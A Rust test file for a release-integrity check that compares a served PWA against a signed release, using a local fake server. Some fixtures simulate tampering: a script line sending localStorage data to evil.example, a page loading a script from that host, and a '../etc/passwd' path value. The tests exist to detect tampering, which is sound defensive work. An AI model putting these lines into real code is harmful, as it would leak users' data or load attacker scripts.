//! GA-401 QA: the check of the PWA app.hersir.dev serves (`web_check`), against a local HTTP server that plays both
//! app.hersir.dev and the release's downloads: a fake release v9.9.9 with hersir-web-9.9.9.zip (its files and
//! hersir-web.json), SHA256SUMS with the zip as its last line, and hersir-9.9.9.sig, signed with a throwaway key by
//! `ssh-keygen -Y sign`, never with Hersir's own keys.
//! - A correct copy matches; one file that differs, is missing, is sent elsewhere or isn't the page at / is a mismatch,
//!   and so is a list that isn't the signed one, a signature by another key, a zip that doesn't match SHA256SUMS or a
//!   SHA256SUMS without the zip.
//! - No answer at all, or a server error (5xx), a refusal or too many requests, from app.hersir.dev or from the release's
//!   downloads, is no verdict: never a mismatch.
//! - The list scripts/web-release.mjs writes is one the check reads (when node is on PATH).
// Linux and macOS only: the release is signed with ssh-keygen, as in release_update_test.
#![cfg(unix)]
use std::collections::{BTreeMap, HashMap};
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use gizai_agents::release_sig;
use gizai_agents::web_check::{self, Outcome, Places};
use sha2::{Digest, Sha256};

const VERSION: &str = "9.9.9";
const TAG: &str = "v9.9.9";
const COMMIT: &str = "4f0c2a9e1b7d3c5a6e8f0b1d2c3e4f5a6b7c8d9e";
const ZIP: &str = "hersir-web-9.9.9.zip";
const SIG: &str = "hersir-9.9.9.sig";

fn sha256(bytes: &[u8]) -> String {
    Sha256::digest(bytes).iter().map(|b| format!("{b:02x}")).collect()
}

fn run(cmd: &mut Command) {
    let o = cmd.stdin(Stdio::null()).output().unwrap();
    assert!(o.status.success(), "{cmd:?}: {}", String::from_utf8_lossy(&o.stderr));
}

// ---------- a local server ----------

/// What the server answers for a path.
#[derive(Clone)]
enum Reply {
    Ok(Vec<u8>),
    Status(u16),
    Redirect(String),
}

/// A local HTTP server: each path's answer is in `routes` (anything else is a 404), and `hits` the paths asked for.
struct Server {
    url: String,
    routes: Arc<Mutex<HashMap<String, Reply>>>,
    hits: Arc<Mutex<Vec<String>>>,
}

impl Server {
    fn start() -> Server {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let url = format!("http://127.0.0.1:{}", listener.local_addr().unwrap().port());
        let routes: Arc<Mutex<HashMap<String, Reply>>> = Arc::default();
        let hits: Arc<Mutex<Vec<String>>> = Arc::default();
        let (r, h) = (routes.clone(), hits.clone());
        std::thread::spawn(move || {
            for conn in listener.incoming() {
                let Ok(conn) = conn else { continue };
                let (r, h) = (r.clone(), h.clone());
                std::thread::spawn(move || answer(conn, &r, &h));
            }
        });
        Server { url, routes, hits }
    }

    fn set(&self, path: &str, reply: Reply) {
        self.routes.lock().unwrap().insert(path.to_string(), reply);
    }

    fn remove(&self, path: &str) {
        self.routes.lock().unwrap().remove(path);
    }

    fn hits(&self) -> Vec<String> {
        self.hits.lock().unwrap().clone()
    }
}

fn answer(mut conn: TcpStream, routes: &Mutex<HashMap<String, Reply>>, hits: &Mutex<Vec<String>>) {
    let _ = conn.set_read_timeout(Some(Duration::from_secs(10)));
    let mut request = Vec::new();
    let mut buf = [0u8; 4096];
    while !request.windows(4).any(|w| w == b"\r\n\r\n") {
        match conn.read(&mut buf) {
            Ok(0) | Err(_) => return,
            Ok(n) => request.extend_from_slice(&buf[..n]),
        }
    }
    let text = String::from_utf8_lossy(&request).to_string();
    let path = text.lines().next().and_then(|l| l.split(' ').nth(1)).unwrap_or("/").to_string();
    hits.lock().unwrap().push(path.clone());
    let reply = routes.lock().unwrap().get(&path).cloned().unwrap_or(Reply::Status(404));
    let (status, body, more) = match reply {
        Reply::Ok(body) => (200, body, String::new()),
        Reply::Status(s) => (s, Vec::new(), String::new()),
        Reply::Redirect(to) => (302, Vec::new(), format!("Location: {to}\r\n")),
    };
    let head = format!("HTTP/1.1 {status} X\r\nContent-Length: {}\r\nConnection: close\r\n{more}\r\n", body.len());
    let _ = conn.write_all(head.as_bytes());
    let _ = conn.write_all(&body);
    let _ = conn.flush();
}

// ---------- a fake release v9.9.9 with its PWA ----------

/// The PWA's files, as npm run build:web leaves them (path, contents).
fn site() -> BTreeMap<String, Vec<u8>> {
    let mut files = BTreeMap::new();
    files.insert("index.html".to_string(), b"<!doctype html><html><head><title>Hersir</title><script type=\"module\" src=\"/assets/web-1a2b.js\"></script></head><body></body></html>\n".to_vec());
    files.insert("assets/web-1a2b.js".to_string(), b"console.log('the Chief, on your phone');\n".to_vec());
    files.insert("assets/web-3c4d.css".to_string(), b"body { margin: 0 }\n".to_vec());
    files.insert("icons/icon-192.png".to_string(), (0u8..=255).cycle().take(3000).collect());
    files.insert("manifest.webmanifest".to_string(), br#"{"name":"Hersir"}"#.to_vec());
    files
}

/// hersir-web.json for `files`, as scripts/web-release.mjs writes it (JSON.stringify(list, null, 2) and a newline).
fn list_of(files: &BTreeMap<String, Vec<u8>>, version: &str, commit: &str) -> Vec<u8> {
    let sums: Vec<String> = files.iter().map(|(p, b)| format!("    \"{p}\": \"{}\"", sha256(b))).collect();
    format!("{{\n  \"app\": \"hersir-web\",\n  \"version\": \"{version}\",\n  \"commit\": \"{commit}\",\n  \"files\": {{\n{}\n  }}\n}}\n", sums.join(",\n")).into_bytes()
}

/// hersir-web-X.Y.Z.zip: the files and the list at its root.
fn zip_of(files: &BTreeMap<String, Vec<u8>>, list: &[u8]) -> Vec<u8> {
    use zip::write::SimpleFileOptions;
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    let options = SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
    for (path, bytes) in files.iter().map(|(p, b)| (p.as_str(), b.as_slice())).chain([(web_check::LIST_NAME, list)]) {
        z.start_file(path, options).unwrap();
        z.write_all(bytes).unwrap();
    }
    z.finish().unwrap().into_inner()
}

/// A new ed25519 key without a passphrase at `<dir>/<name>`.
fn keygen(dir: &Path, name: &str) -> PathBuf {
    let key = dir.join(name);
    run(Command::new("ssh-keygen").args(["-q", "-t", "ed25519", "-N", "", "-C", name, "-f"]).arg(&key));
    key
}

/// `ssh-keygen -Y sign -n hersir-release` by `key` over `message`, as scripts/sign-release.sh signs.
fn sign(dir: &Path, key: &Path, message: &[u8]) -> Vec<u8> {
    let file = dir.join("message");
    let _ = std::fs::remove_file(dir.join("message.sig"));
    std::fs::write(&file, message).unwrap();
    run(Command::new("ssh-keygen").args(["-q", "-Y", "sign", "-n", "hersir-release", "-f"]).arg(key).arg(&file));
    std::fs::read(dir.join("message.sig")).unwrap()
}

/// The fake release and the server that serves it: app.hersir.dev at its root, the release's files under /builds.
struct Fake {
    _tmp: tempfile::TempDir,
    dir: PathBuf,
    key: PathBuf,
    other: PathBuf,
    signers: PathBuf,
    server: Server,
    files: BTreeMap<String, Vec<u8>>,
    list: Vec<u8>,
    zip: Vec<u8>,
    sums: Vec<u8>,
}

impl Fake {
    /// A signed release whose PWA the server serves, every file as signed.
    fn new() -> Fake {
        let tmp = tempfile::tempdir_in(std::env::temp_dir().canonicalize().unwrap()).unwrap();
        let dir = tmp.path().to_path_buf();
        let key = keygen(&dir, "throwaway");
        let other = keygen(&dir, "other");
        let signers = dir.join("signers");
        let public = std::fs::read_to_string(key.with_extension("pub")).unwrap();
        std::fs::write(&signers, format!("hersir-release namespaces=\"hersir-release\" {public}")).unwrap();
        let files = site();
        let list = list_of(&files, VERSION, COMMIT);
        let zip = zip_of(&files, &list);
        let sums = format!(
            "{}  hersir-9.9.9-linux-x86_64.tar.gz\n{}  hersir-9.9.9-macos-arm64.tar.gz\n{}  hersir-9.9.9-windows-x86_64.zip\n{}  {ZIP}\n",
            "a".repeat(64), "b".repeat(64), "c".repeat(64), sha256(&zip)
        ).into_bytes();
        let f = Fake { _tmp: tmp, dir, key, other, signers, server: Server::start(), files, list, zip, sums };
        f.serve_site(&f.files.clone(), &f.list.clone());
        f.serve_release(&f.key.clone());
        f
    }

    /// app.hersir.dev serves `files` and `list`, and index.html at /.
    fn serve_site(&self, files: &BTreeMap<String, Vec<u8>>, list: &[u8]) {
        for (path, bytes) in files {
            self.server.set(&format!("/{path}"), Reply::Ok(bytes.clone()));
        }
        self.server.set("/", Reply::Ok(files["index.html"].clone()));
        self.server.set(&format!("/{}", web_check::LIST_NAME), Reply::Ok(list.to_vec()));
    }

    /// The release's downloads: SHA256SUMS, the zip and the signature by `key` over the tag line and SHA256SUMS.
    fn serve_release(&self, key: &Path) {
        self.server.set("/builds/SHA256SUMS", Reply::Ok(self.sums.clone()));
        self.server.set(&format!("/builds/{ZIP}"), Reply::Ok(self.zip.clone()));
        let sig = sign(&self.dir, key, &release_sig::message(TAG, COMMIT, &self.sums));
        self.server.set(&format!("/builds/{SIG}"), Reply::Ok(sig));
    }

    fn places(&self) -> Places {
        Places { web: self.server.url.clone(), builds: Some(format!("{}/builds", self.server.url)), signers: Some(self.signers.clone()) }
    }

    fn check(&self) -> Outcome {
        web_check::check(&self.places())
    }
}

fn mismatch(o: &Outcome) -> (Option<String>, String) {
    match o {
        Outcome::Mismatch { version, why } => (version.clone(), why.clone()),
        other => panic!("expected a mismatch, got {other:?}"),
    }
}

fn unreachable(o: &Outcome) -> String {
    match o {
        Outcome::Unreachable(why) => why.clone(),
        other => panic!("expected no verdict, got {other:?}"),
    }
}

// ---------- a correct copy ----------

#[test]
fn a_correct_copy_matches_after_every_file_the_list_names_the_page_at_slash_and_the_signed_release_are_read() {
    let f = Fake::new();
    assert_eq!(f.check(), Outcome::Matches { version: VERSION.into() });
    let hits = f.server.hits();
    for path in f.files.keys() {
        assert!(hits.contains(&format!("/{path}")), "it read /{path}: {hits:?}");
    }
    for path in ["/", "/hersir-web.json", "/builds/SHA256SUMS", "/builds/hersir-9.9.9.sig", "/builds/hersir-web-9.9.9.zip"] {
        assert!(hits.contains(&path.to_string()), "it read {path}: {hits:?}");
    }
    // the list first, the release after the files
    assert_eq!(hits[0], "/hersir-web.json");
    assert!(hits.iter().position(|h| h == "/builds/SHA256SUMS") > hits.iter().position(|h| h == "/"));
}

#[test]
fn the_built_in_keys_are_the_default_and_a_throwaway_signature_doesnt_check_with_them() {
    let f = Fake::new();
    assert_eq!(Places::default(), Places { web: "https://app.hersir.dev".into(), builds: None, signers: None });
    assert_eq!(web_check::release_files_url(TAG), "https://github.com/Yotech-AI/hersir/releases/download/v9.9.9");
    let built_in = Places { signers: None, ..f.places() };
    let (version, why) = mismatch(&web_check::check(&built_in));
    assert_eq!(version.as_deref(), Some(VERSION));
    assert!(why.starts_with("the signature of v9.9.9 doesn't check: hersir-9.9.9.sig is signed with a key that isn't one of Hersir's release keys"), "{why}");
}

// ---------- one file differs: a mismatch ----------

#[test]
fn one_file_that_differs_is_a_mismatch_of_the_release_the_list_names() {
    let f = Fake::new();
    f.server.set("/assets/web-1a2b.js", Reply::Ok(b"fetch('https://evil.example/' + localStorage.key)\n".to_vec()));
    let (version, why) = mismatch(&f.check());
    assert_eq!(version.as_deref(), Some(VERSION));
    assert_eq!(why, "assets/web-1a2b.js isn't the file hersir-web.json names");
    // one byte of a binary file
    let f = Fake::new();
    let mut icon = f.files["icons/icon-192.png"].clone();
    icon[1000] ^= 1;
    f.server.set("/icons/icon-192.png", Reply::Ok(icon));
    assert_eq!(mismatch(&f.check()).1, "icons/icon-192.png isn't the file hersir-web.json names");
}

#[test]
fn the_page_at_slash_that_isnt_index_html_is_a_mismatch_even_when_index_html_is() {
    let f = Fake::new();
    f.server.set("/", Reply::Ok(b"<!doctype html><script src=https://evil.example/x.js></script>\n".to_vec()));
    assert_eq!(mismatch(&f.check()), (Some(VERSION.into()), "/ isn't the file hersir-web.json names".into()));
}

#[test]
fn a_file_the_list_names_that_isnt_served_or_is_sent_elsewhere_is_a_mismatch() {
    let f = Fake::new();
    f.server.remove("/assets/web-3c4d.css");
    assert_eq!(mismatch(&f.check()).1, "assets/web-3c4d.css isn't served at its address (HTTP 404)");
    // a redirect is never followed, not even to a copy of the same file on the same server
    let f = Fake::new();
    f.server.set("/elsewhere.js", Reply::Ok(f.files["assets/web-1a2b.js"].clone()));
    f.server.set("/assets/web-1a2b.js", Reply::Redirect(format!("{}/elsewhere.js", f.server.url)));
    assert_eq!(mismatch(&f.check()).1, "assets/web-1a2b.js isn't served at its address (HTTP 302)");
    assert!(!f.server.hits().contains(&"/elsewhere.js".to_string()));
}

#[test]
fn a_list_that_isnt_the_signed_one_is_a_mismatch_even_when_every_file_matches_it() {
    // whoever controls app.hersir.dev writes a list of their own files, for the signed release v9.9.9
    let f = Fake::new();
    let mut files = f.files.clone();
    files.insert("assets/web-1a2b.js".into(), b"steal()\n".to_vec());
    let list = list_of(&files, VERSION, COMMIT);
    f.serve_site(&files, &list);
    let (version, why) = mismatch(&f.check());
    assert_eq!(version.as_deref(), Some(VERSION));
    assert_eq!(why, "the hersir-web.json it serves isn't the one in v9.9.9's signed hersir-web-9.9.9.zip");
    // a list that names one file more than the signed one
    let f = Fake::new();
    let mut files = f.files.clone();
    files.insert("assets/extra.js".into(), b"steal()\n".to_vec());
    f.serve_site(&files, &list_of(&files, VERSION, COMMIT));
    assert_eq!(mismatch(&f.check()).1, "the hersir-web.json it serves isn't the one in v9.9.9's signed hersir-web-9.9.9.zip");
}

#[test]
fn a_list_hersir_cant_read_is_a_mismatch_without_a_version() {
    for (list, why) in [
        (b"<!doctype html>".to_vec(), "its hersir-web.json can't be read: it isn't the PWA's list"),
        (br#"{"app":"other","version":"9.9.9","commit":"4f0c2a9e1b7d3c5a6e8f0b1d2c3e4f5a6b7c8d9e","files":{"index.html":"0000000000000000000000000000000000000000000000000000000000000000"}}"#.to_vec(),
         "its hersir-web.json can't be read: it is the list of \"other\", not of hersir-web"),
        (br#"{"app":"hersir-web","version":"9.9","commit":"4f0c2a9e1b7d3c5a6e8f0b1d2c3e4f5a6b7c8d9e","files":{"index.html":"0000000000000000000000000000000000000000000000000000000000000000"}}"#.to_vec(),
         "its hersir-web.json can't be read: its version, \"9.9\", isn't like 1.2.3"),
        (br#"{"app":"hersir-web","version":"9.9.9","commit":"4f0c2a9e1b7d3c5a6e8f0b1d2c3e4f5a6b7c8d9e","files":{"../etc/passwd":"0000000000000000000000000000000000000000000000000000000000000000","index.html":"0000000000000000000000000000000000000000000000000000000000000000"}}"#.to_vec(),
         "its hersir-web.json can't be read: it names \"../etc/passwd\" without a plain path and a sha256"),
        (br#"{"app":"hersir-web","version":"9.9.9","commit":"4f0c2a9e1b7d3c5a6e8f0b1d2c3e4f5a6b7c8d9e","files":{"app.js":"0000000000000000000000000000000000000000000000000000000000000000"}}"#.to_vec(),
         "its hersir-web.json can't be read: it names no index.html"),
    ] {
        let f = Fake::new();
        f.server.set("/hersir-web.json", Reply::Ok(list));
        let (version, got) = mismatch(&f.check());
        assert_eq!(version, None);
        assert!(got.starts_with(why), "{got} starts with {why}");
    }
}

#[test]
fn no_list_with_a_page_at_slash_is_a_mismatch_but_nothing_served_at_all_is_no_verdict() {
    let f = Fake::new();
    f.server.remove("/hersir-web.json");
    assert_eq!(mismatch(&f.check()), (None, "it serves a page without hersir-web.json".into()));
    f.server.set("/", Reply::Redirect("https://evil.example/".into()));
    assert_eq!(mismatch(&f.check()), (None, "it sends / elsewhere (HTTP 302) and serves no hersir-web.json".into()));
    // not deployed yet: nothing at all
    f.server.remove("/");
    assert_eq!(unreachable(&f.check()), "it serves nothing: no hersir-web.json and HTTP 404 at /");
}

#[test]
fn a_release_signed_with_another_key_or_over_another_sha256sums_or_without_its_signature_is_a_mismatch() {
    let f = Fake::new();
    f.serve_release(&f.other.clone());
    let (version, why) = mismatch(&f.check());
    assert_eq!(version.as_deref(), Some(VERSION));
    assert!(why.starts_with("the signature of v9.9.9 doesn't check: hersir-9.9.9.sig is signed with a key that isn't one of Hersir's release keys"), "{why}");
    // SHA256SUMS changed after it was signed
    let f = Fake::new();
    let mut sums = f.sums.clone();
    sums[0] = if sums[0] == b'a' { b'b' } else { b'a' };
    f.server.set("/builds/SHA256SUMS", Reply::Ok(sums));
    assert_eq!(mismatch(&f.check()).1, "the signature of v9.9.9 doesn't check: hersir-9.9.9.sig doesn't sign this commit and SHA256SUMS");
    // a list that names another commit of the same version
    let f = Fake::new();
    let list = list_of(&f.files, VERSION, &"e".repeat(40));
    f.serve_site(&f.files.clone(), &list);
    assert_eq!(mismatch(&f.check()).1, "the signature of v9.9.9 doesn't check: hersir-9.9.9.sig doesn't sign this commit and SHA256SUMS");
    // no signature yet
    let f = Fake::new();
    f.server.remove("/builds/hersir-9.9.9.sig");
    assert_eq!(mismatch(&f.check()), (Some(VERSION.into()), "Hersir v9.9.9 has no hersir-9.9.9.sig".into()));
}

#[test]
fn a_zip_that_doesnt_match_the_signed_sha256sums_or_a_sha256sums_without_it_is_a_mismatch() {
    let f = Fake::new();
    let mut zip = f.zip.clone();
    let last = zip.len() - 1;
    zip[last] ^= 1;
    f.server.set("/builds/hersir-web-9.9.9.zip", Reply::Ok(zip));
    assert_eq!(mismatch(&f.check()).1, "v9.9.9's hersir-web-9.9.9.zip doesn't match its signed SHA256SUMS");
    // a release from before the PWA: three lines, signed
    let mut f = Fake::new();
    let three: String = String::from_utf8(f.sums.clone()).unwrap().lines().take(3).map(|l| format!("{l}\n")).collect();
    f.sums = three.into_bytes();
    f.serve_release(&f.key.clone());
    assert_eq!(mismatch(&f.check()).1, "the signed SHA256SUMS of v9.9.9 has no hersir-web-9.9.9.zip");
    // the zip's line is there, the zip isn't
    let f = Fake::new();
    f.server.remove("/builds/hersir-web-9.9.9.zip");
    assert_eq!(mismatch(&f.check()).1, "Hersir v9.9.9 has no hersir-web-9.9.9.zip");
}

// ---------- unable to reach it: no verdict ----------

#[test]
fn an_app_hersir_dev_that_cant_be_reached_is_no_verdict_never_a_mismatch() {
    // nothing listens on the port
    let port = TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
    let f = Fake::new();
    let places = Places { web: format!("http://127.0.0.1:{port}"), ..f.places() };
    let why = unreachable(&web_check::check(&places));
    assert!(why.starts_with(&format!("Can't reach http://127.0.0.1:{port}/hersir-web.json: ")), "{why}");
    // an address that doesn't exist
    let places = Places { web: "http://hersir-web-check.invalid".into(), ..f.places() };
    assert!(matches!(web_check::check(&places), Outcome::Unreachable(_)));
}

#[test]
fn server_errors_refusals_and_too_many_requests_are_no_verdict_from_app_hersir_dev_and_from_the_releases_downloads() {
    for status in [500, 502, 503, 504, 401, 403, 407, 408, 429] {
        let f = Fake::new();
        f.server.set("/hersir-web.json", Reply::Status(status));
        assert_eq!(unreachable(&f.check()), format!("{}/hersir-web.json answered HTTP {status}", f.server.url), "list {status}");
        let f = Fake::new();
        f.server.set("/assets/web-1a2b.js", Reply::Status(status));
        assert_eq!(unreachable(&f.check()), format!("{}/assets/web-1a2b.js answered HTTP {status}", f.server.url), "file {status}");
        let f = Fake::new();
        f.server.set("/builds/SHA256SUMS", Reply::Status(status));
        assert_eq!(unreachable(&f.check()), format!("{}/builds/SHA256SUMS answered HTTP {status}", f.server.url), "SHA256SUMS {status}");
    }
    // the release's downloads can't be reached at all
    let port = TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
    let f = Fake::new();
    let places = Places { builds: Some(format!("http://127.0.0.1:{port}")), ..f.places() };
    assert!(matches!(web_check::check(&places), Outcome::Unreachable(_)));
}

#[test]
fn an_allowed_signers_file_that_cant_be_read_is_no_verdict() {
    let f = Fake::new();
    let places = Places { signers: Some(f.dir.join("no-such-file")), ..f.places() };
    assert!(unreachable(&web_check::check(&places)).starts_with("Can't read HERSIR_RELEASE_SIGNERS"));
}

// ---------- the list as scripts/web-release.mjs writes it ----------

#[test]
fn the_list_scripts_web_release_mjs_writes_is_one_the_check_reads_and_the_zip_list_is_found() {
    let f = Fake::new();
    assert_eq!(web_check::list_in_zip(&f.zip).unwrap(), f.list);
    let parsed = web_check::parse_list(&f.list).unwrap();
    assert_eq!(parsed.version, VERSION);
    assert_eq!(parsed.files.len(), f.files.len());
    if Command::new("node").arg("--version").output().is_err() {
        eprintln!("node isn't on PATH: the list of scripts/web-release.mjs isn't checked here");
        return;
    }
    let folder = f.dir.join("dist-web");
    for (path, bytes) in &f.files {
        std::fs::create_dir_all(folder.join(path).parent().unwrap()).unwrap();
        std::fs::write(folder.join(path), bytes).unwrap();
    }
    let script = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../scripts/web-release.mjs");
    run(Command::new("node").arg(&script).args(["list"]).arg(&folder).args([VERSION, COMMIT]));
    let written = std::fs::read(folder.join("hersir-web.json")).unwrap();
    assert_eq!(written, f.list, "scripts/web-release.mjs writes the list byte for byte as this test does");
    assert_eq!(web_check::parse_list(&written).unwrap(), parsed);
}
